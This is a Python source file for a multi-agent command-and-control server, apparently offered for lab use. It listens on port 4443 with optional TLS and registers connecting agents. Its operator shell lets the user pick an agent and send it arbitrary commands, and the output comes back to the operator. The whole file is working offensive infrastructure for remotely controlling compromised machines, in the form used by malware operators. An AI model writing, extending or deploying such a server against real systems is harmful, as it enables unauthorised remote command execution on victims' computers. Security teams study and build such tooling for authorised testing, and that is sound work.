#!/usr/bin/env python3
"""Python multi-agent C2 server for lab use. TLS + length-prefixed JSON."""
import asyncio
import json
import logging
import struct
import ssl
import uuid
from pathlib import Path

logging.basicConfig(filename="c2_audit.log", level=logging.INFO, format="%(asctime)s %(message)s")
log = logging.getLogger("c2")

sessions = {}
current = None

async def handle_agent(reader, writer):
    addr = writer.get_extra_info("peername")
    aid = None
    try:
        while True:
            hdr = await reader.readexactly(4)
            ln = struct.unpack(">I", hdr)[0]
            body = await reader.readexactly(ln)
            frame = json.loads(body.decode())
            if frame.get("type") == "auth":
                aid = frame.get("agent_id") or uuid.uuid4().hex[:8]
                sessions[aid] = {"writer": writer, "addr": addr, "hostname": frame.get("hostname")}
                log.info(f"auth {aid} from {addr}")
                await send_frame(writer, {"type": "auth_ok", "agent_id": aid})
            elif frame.get("type") == "pong":
                sessions.get(aid, {})["last"] = asyncio.get_event_loop().time()
            elif frame.get("type") == "result":
                print(f"[{aid}] {frame.get('output','')[:200]}")
    except Exception as e:
        log.info(f"agent {aid} gone: {e}")
    finally:
        if aid in sessions:
            del sessions[aid]
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass

async def send_frame(writer, obj):
    data = json.dumps(obj).encode()
    writer.write(struct.pack(">I", len(data)) + data)
    await writer.drain()

async def cli():
    global current
    while True:
        line = await asyncio.get_event_loop().run_in_executor(None, input, "c2> ")
        parts = line.strip().split(maxsplit=1)
        if not parts:
            continue
        cmd = parts[0]
        if cmd == "agents":
            print(list(sessions.keys()))
        elif cmd == "use" and len(parts) > 1:
            current = parts[1]
            print(f"using {current}")
        elif cmd == "exit":
            break
        elif current and current in sessions:
            await send_frame(sessions[current]["writer"], {"type": "exec", "cmd": line})

async def main():
    ctx = None
    if Path("server.crt").is_file() and Path("server.key").is_file():
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain("server.crt", "server.key")
        print("TLS enabled")
    else:
        print("TLS disabled (no server.crt/server.key)")
    server = await asyncio.start_server(
        handle_agent, "0.0.0.0", 4443, ssl=ctx
    )
    print("listening 4443")
    asyncio.create_task(cli())
    async with server:
        await server.serve_forever()

if __name__ == "__main__":
    asyncio.run(main())
